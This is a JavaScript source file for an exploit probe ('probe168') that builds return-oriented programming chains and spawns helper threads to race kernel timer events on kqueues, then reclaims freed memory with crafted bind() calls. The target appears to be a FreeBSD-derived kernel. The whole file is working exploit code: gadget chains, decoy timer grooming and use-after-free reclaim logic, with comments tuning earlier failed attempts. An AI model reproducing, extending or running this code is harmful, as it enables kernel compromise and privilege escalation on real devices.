// probe168 — synchroniser + 24 ticklers, 560 decoys.
//
// The wall-clock probes (156-164) failed because slowing the worker also
// delayed the helper's sleep wake by 0.3-1.0 ms, and the delete+bind pair is
// ~300 us under hrtmtx contention.  This probe removes wall-clock waits.
//
// Idea: put a "synchroniser" -15 timer inside the decoy deadline stream, a
// few hundred tasks *ahead* of the victim in the system taskqueue, on its own
// kqueue Ks.  A helper blocks in kevent(Ks).  When the worker reaches the
// synchroniser task it activates the knote and wakes the helper.  At that
// moment the victim (deadline later than the synchroniser, and already
// enqueued because the HPET callback runs ahead of the worker) is a fixed
// number of tasks behind in the FIFO queue.  The helper deletes the victim
// and binds; the margin is measured in tasks, not wall time, so it scales
// with the worker load.
//
// probe165 (14 ticklers) woke at D+305 us and probe167 (18) at D+407 us,
// but the victim still was not enqueued.  The condition at a synchroniser
// D-Delta is Q > 2*Delta, i.e. w > 1.77*Delta/(span-Delta).  With 24
// ticklers and 560 decoys, w should exceed ~3 us for the D-300 sync, while
// the D-200/-100 syncs need less.  The wake is load-adaptive, so the extra
// ticklers do not delay it.
//
// Decoys: 600, slope 1.5 us, C=4.8 ms.  The deadline stream spans ~0.53 ms;
// with a ~0.88 us interval, a synchroniser at D-300 us has ~340 decoys
// between it and the victim.
const P165_NDEC = 560;
const P165_NVIC = 3;
const P165_NSYNC = 3;
const P165_NTICK = 24;
const P165_SLOPE_NS = 1500;
const P165_C_NS = 4800000;
const P165_VIC_NS = 4800000;
const P165_SYNC_NS = [4500000, 4600000, 4700000];
const P165_GET_NS = 100000000;
const P165_MAIN_NS = 20000000;
const P165_PARK_NS = 100000000000;
const P165_SA_LEN = 128;
const P165_DEC_ID0 = 0x1000;
const P165_VIC_ID0 = 0x3000;

function poc_run() {
  const t = native_context.targets;
  const b = Number(t.errno_fn) - OFFSETS.lk_errno;
  const S = (rva) => b + rva;
  const backing = native_context.stage.backing;
  const MOV_EDI = native_context.module + 0x25b5a51;

  const KEVENT = S(0x1b4b0);
  const KQUEUE = S(0x1d2d0);
  const SOCKET = S(0x1bb10);
  const BIND = S(0x1d210);
  const THR_NEW = S(0x1d470);

  const m = (n) => {
    const p = malloc(n);
    for (let i = 0; i < n; i++) write8(p + i, 0);
    return p;
  };
  const US = 1n << 64n;
  const frac_ns = (ns) => (BigInt(ns) * US) / 1000000000n;
  const ts_ns = (ns) => {
    const p = m(16);
    write64(p + 0, BigInt(Math.floor(ns / 1000000000)));
    write64(p + 8, BigInt(ns % 1000000000));
    return p;
  };
  const chAt = (base, i, ident, filter, flags, fflags, data, udata) => {
    const p = base + i * 0x20;
    write64(p + 0, ident);
    write16(p + 8, filter);
    write16(p + 10, flags);
    write32(p + 12, fflags);
    write64(p + 16, data);
    write64(p + 24, udata);
  };
  const slot = (off) => backing + RESULT_OFF + off;
  const kSlot = slot(0x500);
  const kdSlot = slot(0x508);
  const ksSlots = [slot(0x520), slot(0x528), slot(0x530)];
  const fdSlots = [slot(0x540), slot(0x548), slot(0x550)];

  const tsGet = ts_ns(P165_GET_NS);
  const tsMain = ts_ns(P165_MAIN_NS);
  const tsPark = ts_ns(P165_PARK_NS);

  const decTs = m(P165_NDEC * 16);
  const decCh = m(P165_NDEC * 0x20);
  for (let i = 0; i < P165_NDEC; i++) {
    const ns = P165_C_NS - P165_SLOPE_NS * i;
    write64(decTs + i * 16 + 0, 0n);
    write64(decTs + i * 16 + 8, frac_ns(ns));
    chAt(decCh, i, P165_DEC_ID0 + i, -15, 0x1 | 0x10, 0, decTs + i * 16, 0);
  }

  const vicTs = m(P165_NVIC * 16);
  const vicCh = m(P165_NVIC * 0x20);
  for (let j = 0; j < P165_NVIC; j++) {
    write64(vicTs + j * 16 + 0, 0n);
    write64(vicTs + j * 16 + 8, frac_ns(P165_VIC_NS));
    chAt(vicCh, j, P165_VIC_ID0 + j, -15, 0x1 | 0x10, 0, vicTs + j * 16, 0);
  }
  const delCh = m(P165_NVIC * 0x20);
  for (let j = 0; j < P165_NVIC; j++)
    chAt(delCh, j, P165_VIC_ID0 + j, -15, 0x2, 0, 0, 0);

  const syncTs = [];
  const syncCh = m(P165_NSYNC * 0x20);
  for (let j = 0; j < P165_NSYNC; j++) {
    const p = m(16);
    write64(p + 0, 0n);
    write64(p + 8, frac_ns(P165_SYNC_NS[j]));
    syncTs.push(p);
    chAt(syncCh, j, 0x5000 + j, -15, 0x1 | 0x10, 0, p, 0);
  }

  const saBuf = m(P165_NVIC * P165_SA_LEN);
  for (let j = 0; j < P165_NVIC; j++) {
    const sa = saBuf + j * P165_SA_LEN;
    write8(sa + 0, P165_SA_LEN);
    write8(sa + 1, 2);
    write64(sa + 0x58, 0xffffffffdeadbeefn);
    write64(sa + 0x60, 0n);
  }

  const evbuf = m(8 * 0x20);
  const stamps = {};
  for (const name of ['tm1', 'ta', 'h0', 'b0', 'h1', 'b1', 'h2', 'b2'])
    stamps[name] = m(16);
  const stampCall = (buf) => [
    t.pop_rax, 232, t.pop_rdi, 4, t.pop_rsi, buf, t.syscall_wrapper,
  ];

  // ---- three synchroniser helpers ---------------------------------------
  const helpers = [];
  for (let j = 0; j < P165_NSYNC; j++) {
    const hst = m(0x800);
    const hparam = m(0x68);
    const htl = m(0x40);
    const hct = m(8);
    const hpt = m(8);
    const hH = hst + 0x400;
    const hb = [];
    const B = (x) => hb.push(x);
    B(t.pop_rax);
    B(t.ret);
    // block on the synchroniser kqueue Ks_j
    B(t.pop_rdi); B(ksSlots[j]); B(MOV_EDI);
    B(t.pop_rsi); B(0);
    B(t.pop_rdx); B(0);
    B(t.pop_rcx); B(evbuf);
    B(t.pop_r8); B(1);
    B(t.pop_r9); B(tsGet);
    B(KEVENT);
    B(t.pop_rdi); B(slot(0x600 + j * 8)); B(t.store_rax);
    for (const w of stampCall(stamps['h' + j])) B(w);
    // delete victim j on K
    B(t.pop_rdi); B(kSlot); B(MOV_EDI);
    B(t.pop_rsi); B(delCh + j * 0x20);
    B(t.pop_rdx); B(1);
    B(t.pop_rcx); B(0);
    B(t.pop_r8); B(0);
    B(t.pop_r9); B(0);
    B(KEVENT);
    // reclaim
    B(t.pop_rdi); B(fdSlots[j]); B(MOV_EDI);
    B(t.pop_rsi); B(saBuf + j * P165_SA_LEN);
    B(t.pop_rdx); B(P165_SA_LEN);
    B(BIND);
    for (const w of stampCall(stamps['b' + j])) B(w);
    const park = hb.length;
    const parkSeq = park + 2;
    B(t.pop_rsp); B(hH + parkSeq * 8);
    B(t.pop_rax); B(240);
    B(t.pop_rdi); B(tsPark);
    B(t.pop_rsi); B(0);
    B(t.syscall_wrapper);
    B(t.pop_rsp); B(hH + parkSeq * 8);
    for (let i = 0; i < hb.length; i++) write64(hH + i * 8, hb[i]);
    write64(hparam + 0x00, t.pop_rax);
    write64(hparam + 0x10, hst);
    write64(hparam + 0x18, 0x400);
    write64(hparam + 0x20, htl);
    write64(hparam + 0x30, hct);
    write64(hparam + 0x38, hpt);
    helpers.push({ hst, hH, hparam });
  }

  // ---- ticklers ----------------------------------------------------------
  const tickers = [];
  for (let k = 0; k < P165_NTICK; k++) {
    const st = m(0x400);
    const tl = m(0x40);
    const ct = m(8);
    const pt = m(8);
    const tev = m(0x20);
    const H = st + 0x200;
    const BODY = H + 16;
    let ci = 0;
    const e = (x) => {
      write64(H + ci * 8, x);
      ci++;
    };
    e(t.pop_rax);
    e(t.ret);
    e(t.pop_rdi);
    e(0);
    e(MOV_EDI);
    e(t.pop_rsi);
    e(0);
    e(t.pop_rdx);
    e(0);
    e(t.pop_rcx);
    e(tev);
    e(t.pop_r8);
    e(1);
    e(t.pop_r9);
    e(0);
    e(KEVENT);
    e(t.pop_rsp);
    e(BODY);
    const param = m(0x68);
    write64(param + 0x00, t.pop_rax);
    write64(param + 0x10, st);
    write64(param + 0x18, 0x200);
    write64(param + 0x20, tl);
    write64(param + 0x30, ct);
    write64(param + 0x38, pt);
    tickers.push({ st, H, param });
  }
  for (const th of tickers) write64(th.H + 16 + 8, kdSlot);

  // ---- main chain --------------------------------------------------------
  const calls = [];
  const nextSlot = () => backing + RESULT_OFF + (calls.length + 1) * 8;

  for (let j = 0; j < P165_NVIC; j++) {
    calls.push({
      raw: [
        t.pop_rdi, 2, t.pop_rsi, 2, t.pop_rdx, 0,
        SOCKET,
        t.pop_rdi, fdSlots[j], t.store_rax,
      ],
      tag: 'sock' + j,
    });
  }
  calls.push({ raw: [KQUEUE, t.pop_rdi, kSlot, t.store_rax], tag: 'kq' });
  calls.push({ raw: [KQUEUE, t.pop_rdi, kdSlot, t.store_rax], tag: 'kqd' });
  for (let j = 0; j < P165_NSYNC; j++)
    calls.push({ raw: [KQUEUE, t.pop_rdi, ksSlots[j], t.store_rax], tag: 'ks' + j });

  for (let k = 0; k < P165_NTICK; k++)
    calls.push({ address: THR_NEW, args: [tickers[k].param, 0x68], tag: 'thr' + k });
  for (let j = 0; j < P165_NSYNC; j++)
    calls.push({ address: THR_NEW, args: [helpers[j].hparam, 0x68], tag: 'help' + j });
  calls.push({ raw: stampCall(stamps.tm1), tag: 'tm1' });

  // arm the synchronisers (before the victims/decoys)
  for (let j = 0; j < P165_NSYNC; j++) {
    calls.push({
      raw: [
        t.pop_rdi, ksSlots[j], MOV_EDI,
        t.pop_rsi, syncCh + j * 0x20,
        t.pop_rdx, 1,
        t.pop_rcx, 0,
        t.pop_r8, 0,
        t.pop_r9, 0,
        KEVENT,
      ],
      tag: 'sync' + j,
    });
  }
  // arm the victims on K
  const vicSlot = nextSlot();
  calls.push({
    raw: [
      t.pop_rdi, kSlot, MOV_EDI,
      t.pop_rsi, vicCh,
      t.pop_rdx, P165_NVIC,
      t.pop_rcx, 0,
      t.pop_r8, 0,
      t.pop_r9, 0,
      KEVENT,
      t.pop_rdi, vicSlot, t.store_rax,
    ],
    tag: 'vic',
  });
  calls.push({ raw: stampCall(stamps.ta), tag: 'ta' });

  // decoys last
  const decSlot = nextSlot();
  calls.push({
    raw: [
      t.pop_rdi, kdSlot, MOV_EDI,
      t.pop_rsi, decCh,
      t.pop_rdx, P165_NDEC,
      t.pop_rcx, 0,
      t.pop_r8, 0,
      t.pop_r9, 0,
      KEVENT,
      t.pop_rdi, decSlot, t.store_rax,
    ],
    tag: 'dec',
  });

  calls.push({
    raw: [t.pop_rax, 240, t.pop_rdi, tsMain, t.pop_rsi, 0, t.syscall_wrapper],
    tag: 'mainwait',
  });
  const getSlot = nextSlot();
  calls.push({
    raw: [
      t.pop_rdi, kSlot, MOV_EDI,
      t.pop_rsi, 0,
      t.pop_rdx, 0,
      t.pop_rcx, evbuf,
      t.pop_r8, 8,
      t.pop_r9, ts_ns(0),
      KEVENT,
      t.pop_rdi, getSlot, t.store_rax,
    ],
    tag: 'get',
  });

  const outputs = [
    { tag: 'ev', addr: evbuf, length: 64 },
    { tag: 'tm1', addr: stamps.tm1, length: 16 },
    { tag: 'ta', addr: stamps.ta, length: 16 },
  ];
  for (let j = 0; j < P165_NSYNC; j++) {
    outputs.push({ tag: 'h' + j, addr: stamps['h' + j], length: 16 });
    outputs.push({ tag: 'b' + j, addr: stamps['b' + j], length: 16 });
  }
  globalThis.PROBE_OUTPUTS = outputs;
  return calls;
}
